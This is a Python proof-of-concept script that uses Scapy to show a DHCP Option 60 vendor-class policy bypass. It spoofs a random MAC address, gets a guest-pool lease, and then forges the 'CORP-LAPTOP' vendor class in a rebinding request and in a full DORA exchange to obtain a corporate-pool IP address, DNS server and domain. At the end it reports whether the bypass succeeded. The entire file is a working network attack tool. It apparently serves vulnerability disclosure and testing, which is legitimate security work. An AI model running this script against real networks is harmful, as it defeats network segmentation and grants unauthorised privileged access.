#!/usr/bin/env python3
"""
PoC: DHCP Option 60 (Vendor Class Identifier) Policy Bypass

Demonstrates that DHCP servers blindly trust client-supplied Option 60
for pool/policy classification, allowing attackers to obtain privileged
network configurations by forging a single DHCP option.

Attack flow:
  Phase 1 - Normal DORA (no Option 60) → assigned to guest pool
  Phase 2 - Single DHCPREQUEST with forged Option 60 (REBINDING) → test reclassification
  Phase 3 - Full DORA with forged Option 60 → assigned to corp pool
"""

from scapy.all import *
import sys
import time
import random
import threading
import argparse

conf.checkIPaddr = False
conf.verb = 0

VENDOR_CLASS_CORP = "CORP-LAPTOP"


def detect_interface():
    for iface in get_if_list():
        if iface == "lo":
            continue
        try:
            addr = get_if_addr(iface)
            if addr and addr != "0.0.0.0" and addr.startswith("10."):
                return iface
        except Exception:
            continue
    return "eth0"


def generate_fake_mac():
    b = [0x02] + [random.randint(0, 255) for _ in range(5)]
    return ":".join(f"{x:02x}" for x in b)


def mac_to_bytes(mac_str):
    return bytes.fromhex(mac_str.replace(":", ""))


def sniff_dhcp_reply(iface, xid, msg_types, timeout=12):
    result = [None]

    def stop_check(pkt):
        if pkt.haslayer(DHCP) and pkt.haslayer(BOOTP):
            if pkt[BOOTP].xid == xid:
                for o in pkt[DHCP].options:
                    if isinstance(o, tuple) and o[0] == "message-type" and o[1] in msg_types:
                        result[0] = pkt
                        return True
        return False

    sniff(iface=iface, filter="udp and src port 67", stop_filter=stop_check, timeout=timeout)
    return result[0]


def extract_params(pkt):
    if not pkt:
        return None
    opts = {}
    for o in pkt[DHCP].options:
        if isinstance(o, tuple) and len(o) >= 2:
            opts[o[0]] = o[1]

    domain = opts.get("domain", "N/A")
    if isinstance(domain, bytes):
        domain = domain.decode("utf-8", errors="replace")

    return {
        "status": "ACK" if opts.get("message-type") == 5 else "NAK",
        "ip": pkt[BOOTP].yiaddr,
        "router": opts.get("router", "N/A"),
        "dns": opts.get("name_server", "N/A"),
        "domain": domain,
        "server_id": opts.get("server_id", "N/A"),
    }


def dhcp_dora(iface, mac, vendor_class=None, label=""):
    xid = random.randint(1, 0xFFFFFFFF)
    chaddr = mac_to_bytes(mac) + b"\x00" * 10

    disc_opts = [("message-type", "discover"), ("param_req_list", [1, 3, 6, 15, 119])]
    if vendor_class:
        disc_opts.append(("vendor_class_id", vendor_class))
    disc_opts.append("end")

    discover = (
        Ether(dst="ff:ff:ff:ff:ff:ff", src=mac)
        / IP(src="0.0.0.0", dst="255.255.255.255")
        / UDP(sport=68, dport=67)
        / BOOTP(op=1, xid=xid, chaddr=chaddr)
        / DHCP(options=disc_opts)
    )

    vc_info = f" Option60='{vendor_class}'" if vendor_class else " (no Option 60)"
    print(f"\n[{label}] DHCPDISCOVER{vc_info}")

    offer_box = [None]
    def _sniff_offer():
        offer_box[0] = sniff_dhcp_reply(iface, xid, [2], timeout=12)

    t = threading.Thread(target=_sniff_offer)
    t.start()
    time.sleep(0.5)
    sendp(discover, iface=iface, verbose=False)
    t.join(timeout=15)

    offer = offer_box[0]
    if not offer:
        print(f"[{label}] TIMEOUT: No DHCPOFFER")
        return None

    op = extract_params(offer)
    print(f"[{label}] DHCPOFFER -> IP={op['ip']}")

    req_opts = [
        ("message-type", "request"),
        ("server_id", op["server_id"]),
        ("requested_addr", op["ip"]),
        ("param_req_list", [1, 3, 6, 15, 119]),
    ]
    if vendor_class:
        req_opts.append(("vendor_class_id", vendor_class))
    req_opts.append("end")

    request = (
        Ether(dst="ff:ff:ff:ff:ff:ff", src=mac)
        / IP(src="0.0.0.0", dst="255.255.255.255")
        / UDP(sport=68, dport=67)
        / BOOTP(op=1, xid=xid, chaddr=chaddr)
        / DHCP(options=req_opts)
    )

    print(f"[{label}] DHCPREQUEST for {op['ip']}{vc_info}")

    ack_box = [None]
    def _sniff_ack():
        ack_box[0] = sniff_dhcp_reply(iface, xid, [5, 6], timeout=12)

    t = threading.Thread(target=_sniff_ack)
    t.start()
    time.sleep(0.5)
    sendp(request, iface=iface, verbose=False)
    t.join(timeout=15)

    ack = ack_box[0]
    if not ack:
        print(f"[{label}] TIMEOUT: No DHCPACK/NAK")
        return None

    result = extract_params(ack)
    if result["status"] == "NAK":
        print(f"[{label}] Received DHCPNAK!")
        return result

    print(f"[{label}] DHCPACK:")
    print(f"         IP     = {result['ip']}")
    print(f"         DNS    = {result['dns']}")
    print(f"         Domain = {result['domain']}")
    print(f"         Router = {result['router']}")
    return result


def dhcp_release(iface, mac, client_ip, server_ip):
    release = (
        Ether(dst="ff:ff:ff:ff:ff:ff", src=mac)
        / IP(src=client_ip, dst=server_ip)
        / UDP(sport=68, dport=67)
        / BOOTP(
            op=1,
            xid=random.randint(1, 0xFFFFFFFF),
            ciaddr=client_ip,
            chaddr=mac_to_bytes(mac) + b"\x00" * 10,
        )
        / DHCP(options=[("message-type", "release"), ("server_id", server_ip), "end"])
    )
    sendp(release, iface=iface, verbose=False)
    print(f"[RELEASE] DHCPRELEASE for {client_ip}")


def single_request_rebind(iface, mac, ciaddr, vendor_class, label=""):
    """PoC core: send a single DHCPREQUEST (REBINDING) with forged Option 60."""
    xid = random.randint(1, 0xFFFFFFFF)
    chaddr = mac_to_bytes(mac) + b"\x00" * 10

    req_opts = [
        ("message-type", "request"),
        ("param_req_list", [1, 3, 6, 15, 119]),
        ("vendor_class_id", vendor_class),
        "end",
    ]

    request = (
        Ether(dst="ff:ff:ff:ff:ff:ff", src=mac)
        / IP(src=ciaddr, dst="255.255.255.255")
        / UDP(sport=68, dport=67)
        / BOOTP(op=1, xid=xid, ciaddr=ciaddr, chaddr=chaddr)
        / DHCP(options=req_opts)
    )

    print(f"\n[{label}] Single DHCPREQUEST (REBINDING)")
    print(f"         ciaddr={ciaddr}, Option60='{vendor_class}'")

    ack_box = [None]
    def _sniff():
        ack_box[0] = sniff_dhcp_reply(iface, xid, [5, 6], timeout=12)

    t = threading.Thread(target=_sniff)
    t.start()
    time.sleep(0.5)
    sendp(request, iface=iface, verbose=False)
    t.join(timeout=15)

    ack = ack_box[0]
    if not ack:
        print(f"[{label}] TIMEOUT: No reply")
        return None

    result = extract_params(ack)
    if result["status"] == "NAK":
        print(f"[{label}] Received DHCPNAK")
        return result

    print(f"[{label}] DHCPACK:")
    print(f"         IP     = {result['ip']}")
    print(f"         DNS    = {result['dns']}")
    print(f"         Domain = {result['domain']}")
    return result


def ip_in_range(ip, lo, hi):
    parts = ip.split(".")
    if len(parts) != 4:
        return False
    last = int(parts[3])
    return lo <= last <= hi


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--server-name", required=True)
    args = parser.parse_args()

    iface = detect_interface()
    mac = generate_fake_mac()
    print(f"[*] Interface : {iface}")
    print(f"[*] Fake MAC  : {mac}")
    print(f"[*] Target    : {args.server_name}")

    # ── Phase 1: Normal DORA (guest) ─────────────────────────
    print(f"\n{'#' * 60}")
    print("# PHASE 1 — Normal DORA (no Option 60 → expect GUEST pool)")
    print(f"{'#' * 60}")

    p1 = dhcp_dora(iface, mac, vendor_class=None, label="P1")
    if not p1 or p1.get("status") != "ACK":
        print("[FATAL] Phase 1 failed, aborting.")
        return 1

    time.sleep(2)

    # ── Phase 2: Single DHCPREQUEST with Option 60 ───────────
    print(f"\n{'#' * 60}")
    print("# PHASE 2 — Single DHCPREQUEST with Option 60='CORP-LAPTOP'")
    print(f"#  (REBINDING with ciaddr={p1['ip']} from Phase 1)")
    print(f"{'#' * 60}")

    p2 = single_request_rebind(iface, mac, p1["ip"], VENDOR_CLASS_CORP, label="P2")

    time.sleep(2)

    # ── Phase 3: Release + full DORA with Option 60 ──────────
    print(f"\n{'#' * 60}")
    print("# PHASE 3 — Release → full DORA with Option 60='CORP-LAPTOP'")
    print(f"{'#' * 60}")

    if p1.get("server_id") and p1["server_id"] != "N/A":
        dhcp_release(iface, mac, p1["ip"], p1["server_id"])
        time.sleep(2)

    p3 = dhcp_dora(iface, mac, vendor_class=VENDOR_CLASS_CORP, label="P3")

    # ── Summary ──────────────────────────────────────────────
    print(f"\n{'=' * 60}")
    print(f" RESULTS — {args.server_name}")
    print(f"{'=' * 60}")

    def fmt(phase, name):
        if not phase:
            return f"  {name}: NO REPLY"
        if phase.get("status") == "NAK":
            return f"  {name}: DHCPNAK"
        return (
            f"  {name}: IP={phase['ip']}  DNS={phase['dns']}  "
            f"Domain={phase['domain']}"
        )

    print(fmt(p1, "Phase1-Guest "))
    print(fmt(p2, "Phase2-Rebind"))
    print(fmt(p3, "Phase3-Corp  "))

    bypass_full = False
    bypass_rebind = False

    if p1 and p3 and p1["status"] == "ACK" and p3["status"] == "ACK":
        if p1["dns"] != p3["dns"] or p1["domain"] != p3["domain"]:
            bypass_full = True
        if p1["ip"] != p3["ip"]:
            bypass_full = True

    if p2 and p2.get("status") == "ACK" and p1:
        if p2["dns"] != p1["dns"] or p2["domain"] != p1["domain"]:
            bypass_rebind = True

    print()
    if bypass_full:
        print(f"[SUCCESS] Option 60 vendor-class bypass CONFIRMED on {args.server_name}")
        print(f"  Same MAC got different configs by adding Option 60='{VENDOR_CLASS_CORP}'")
        if p1["dns"] != p3["dns"]:
            print(f"    DNS:    {p1['dns']} → {p3['dns']}")
        if p1["domain"] != p3["domain"]:
            print(f"    Domain: {p1['domain']} → {p3['domain']}")
        if p1["ip"] != p3["ip"]:
            g_ok = "✓" if ip_in_range(p1["ip"], 200, 250) else "?"
            c_ok = "✓" if ip_in_range(p3["ip"], 100, 150) else "?"
            print(f"    IP:     {p1['ip']} ({g_ok} guest) → {p3['ip']} ({c_ok} corp)")
    else:
        print(f"[FAIL] Full DORA bypass NOT confirmed on {args.server_name}")

    if bypass_rebind:
        print(f"[SUCCESS] Single-REQUEST reclassification also worked!")
        print(f"    Server re-evaluated Option 60 on REBINDING REQUEST")
    elif p2 and p2.get("status") == "NAK":
        print(f"[INFO] Single-REQUEST variant: server sent NAK (rejects cross-pool rebind)")
    elif p2 is None:
        print(f"[INFO] Single-REQUEST variant: no reply (server may ignore)")
    else:
        print(f"[INFO] Single-REQUEST variant: ACK but same params (no reclassification)")

    print(f"{'=' * 60}")
    return 0 if bypass_full else 1


if __name__ == "__main__":
    sys.exit(main())
